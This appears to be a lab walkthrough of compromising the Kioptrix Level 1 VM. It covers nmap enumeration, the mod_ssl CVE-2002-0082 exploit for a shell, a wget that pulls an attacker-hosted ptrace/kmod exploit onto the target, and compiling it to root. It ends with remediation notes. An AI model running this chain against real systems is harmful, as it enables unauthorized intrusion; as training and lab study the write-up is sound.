# Kioptrix Level 1 — Walkthrough to Root

> Vulnerable VM walkthrough (VulnHub / OSCP-style). Remote code execution via an
> outdated `mod_ssl`, then local privilege escalation to root via a Linux 2.4
> kernel bug.

**Disclaimer:** This was performed in an isolated lab against a VM I control.
Only test systems you own or are explicitly authorized to assess.

---

## Summary

Kioptrix Level 1 falls through a two-stage chain: a **remote** exploit against an
outdated Apache/`mod_ssl` service gives a foothold as the unprivileged `apache`
user, and a **local** kernel exploit escalates that foothold to root. This
remote-then-local pattern is the standard shape of most host compromises.

| Field | Value |
| --- | --- |
| Target | `192.168.169.138` (Kioptrix Level 1) |
| Attacker | Kali Linux, `192.168.169.137` |
| Network | VMware NAT, same subnet |
| Initial access | `mod_ssl` "OpenFuck" / OpenLuck — CVE-2002-0082 |
| Privilege escalation | Linux 2.4 ptrace/kmod local root — CVE-2003-0127 |
| Result | `uid=0(root)` |

**Attack path**

1. Enumerate services and identify the vulnerable `mod_ssl` version.
2. Exploit `mod_ssl` on 443 to get a shell as `apache`.
3. Host the privilege-escalation source on Kali and pull it onto the target over HTTP.
4. Compile and run the ptrace/kmod exploit to get a root shell.
5. Confirm `uid=0`.

---

## 1. Enumeration

Fast TCP sweep across all ports, then versions + default scripts on the open ones.
Avoid a full `-sU` UDP scan with `-A` — it's the slowest scan there is.

```bash
# Fast full TCP port sweep
sudo nmap -sS -T4 -p- --min-rate 1000 192.168.169.138

# Versions + default scripts on the open ports
sudo nmap -sV -sC -p 80,443,139,445 192.168.169.138
```

| Port | Service | Note |
| --- | --- | --- |
| 22/tcp | OpenSSH | Legacy algorithms; no known credentials |
| 80/tcp | Apache httpd | Web server |
| 139/445 | Samba | Old version, alternative `trans2open` path |
| 443/tcp | Apache + mod_ssl | The way in |

The `mod_ssl` version string on 443 is the critical detail:

```bash
nmap -sV -p 443 192.168.169.138
```

![nmap -sV -p 443 showing Apache 1.3.20 / mod_ssl 2.8.4 / OpenSSL 0.9.6b](images/nmap-version.png)

`Apache/1.3.20 ... mod_ssl/2.8.4 OpenSSL/0.9.6b` is exactly the stack CVE-2002-0082
targets.

---

## 2. Initial Access — mod_ssl (CVE-2002-0082)

`mod_ssl` 2.8.x on 443 is vulnerable to the **OpenFuck / OpenLuck** exploit
(CVE-2002-0082), a buffer overflow giving remote code execution. On modern Kali the
original exploit needs small fixes to compile, so use an updated version (commonly
the maintained GitHub fork, sometimes labelled `OpenFuck`/`764.c`).

Running it yields a shell as the web-server user:

![mod_ssl exploit spawning a shell; whoami returns apache](images/apache-foothold.png)

```
whoami
apache
hostname
kioptrix.level1
```

This is the foothold: RCE as the unprivileged `apache` user, no login required. The
prompt (`bash-2.05$`) has no job control — expected for this kind of shell.

**Dead ends:**

- `sudo -l` just prompts for a password you don't have.
- SSH uses legacy algorithms and has no known credentials. To even reach its login
  prompt, modern OpenSSH needs:
  ```bash
  ssh 192.168.169.138 \
    -oKexAlgorithms=+diffie-hellman-group1-sha1 \
    -oHostKeyAlgorithms=+ssh-rsa \
    -c aes128-cbc
  ```

---

## 3. Transferring the Privilege-Escalation Exploit

The `mod_ssl` exploit tries to auto-download the local-root source
(`ptrace-kmod.c`) over HTTPS. The old box can't negotiate modern TLS, so the
download fails (`Unable to establish SSL connection`), leaving an empty file that
won't compile (`undefined reference to 'main'`).

The fix: host the exploit yourself over plain HTTP, which the box's old `wget`
handles fine.

**On Kali** — grab the exploit and serve it:

```bash
searchsploit -m 3 ptrace-kmod          # copies 3.c locally
cd ~/Kioptrix/OpenFuck
sudo python3 -m http.server 80         # leave this running
```

`searchsploit -m 3` pulls "Linux Kernel 2.2.x/2.4.x - 'ptrace/kmod' Local
Privilege Escalation" (CVE-2003-0127). The Python server takes over the terminal —
use a second terminal for everything else.

**On the victim (apache shell)** — pull it into a writable directory:

```bash
cd /tmp
wget http://192.168.169.137/3.c
```

### Three mistakes worth avoiding

1. The `wget` IP is always the **attacker** (Kali, `.137`), never the victim
   (`.138`). Pointing it at the target returns `404` — the box asks its own web
   server for a file it doesn't have.

   ![wget pointed at the victim returns 404](images/wget-404.png)

2. The web server must actually be running. `Connection refused` means nothing is
   listening — start `python3 -m http.server` first and leave it up.
3. Filenames must match on both ends.

Confirmation it worked: the Python server logs
`192.168.169.138 - - "GET /3.c" 200`.

---

## 4. Privilege Escalation — ptrace/kmod (CVE-2003-0127)

Compile and run in `/tmp`:

```bash
cd /tmp
gcc -o exploit 3.c
./exploit
```

This is the Linux 2.4 ptrace/kmod local root (CVE-2003-0127). It abuses a race in
how the kernel spawns the module loader (`modprobe`): a traced child injects
shellcode into that root-owned helper as it's created, giving a root shell.

The box's old gcc 2.96 throws a harmless `no newline at end of file` **warning** —
it still works. A successful run:

```
[+] Attached to 12142
[+] Waiting for signal
[+] Signal caught
[+] Shellcode placed at 0x4001189d
[+] Now wait for suid shell ...
```

> **Gotcha:** the resulting shell has no job control and echoes oddly, so commands
> typed too fast run together (e.g. `id` + `whoami` → `idwhoami: command not
> found`). Type one command at a time.

---

## 5. Proof of Root

```
id
uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel)
```

![Full escalation ending in uid=0(root)](images/proof-of-root.png)

Kioptrix Level 1 predates the `user.txt`/`root.txt` convention, so the proof is
simply operating as root — reading `/etc/shadow` or dropping into `/root`.

---

## Remediation

- Patch or retire the vulnerable `mod_ssl` / Apache 1.3.x stack (CVE-2002-0082).
- Keep the kernel current — the 2.4 ptrace/kmod flaw (CVE-2003-0127) is equally old.
- Run the web server as a low-privilege account with no path to a local root
  exploit, and restrict outbound access so a compromised service can't pull tooling.

## Takeaways

- **Remote-then-local** is the core pattern: a remote service exploit gets a
  foothold as a weak user, then a local kernel exploit escalates to root.
- When auto-download inside an exploit fails on an old target, host the file
  yourself over plain HTTP and `wget` it.
- In a file transfer, the IP you `wget` from is always the **attacker**.
- Samba on 139/445 is a second, independent path to root (the `trans2open`
  overflow).

## References

- CVE-2002-0082 — mod_ssl / OpenSSL buffer overflow
- CVE-2003-0127 — Linux 2.4 ptrace/kmod local privilege escalation
- Exploit-DB #3 — ptrace/kmod local root

---

## Repo layout

```
.
├── README.md
└── images/
    ├── nmap-version.png
    ├── apache-foothold.png
    ├── wget-404.png
    └── proof-of-root.png
```

Save your screenshots into `images/` with the filenames above and they'll render
inline on GitHub.
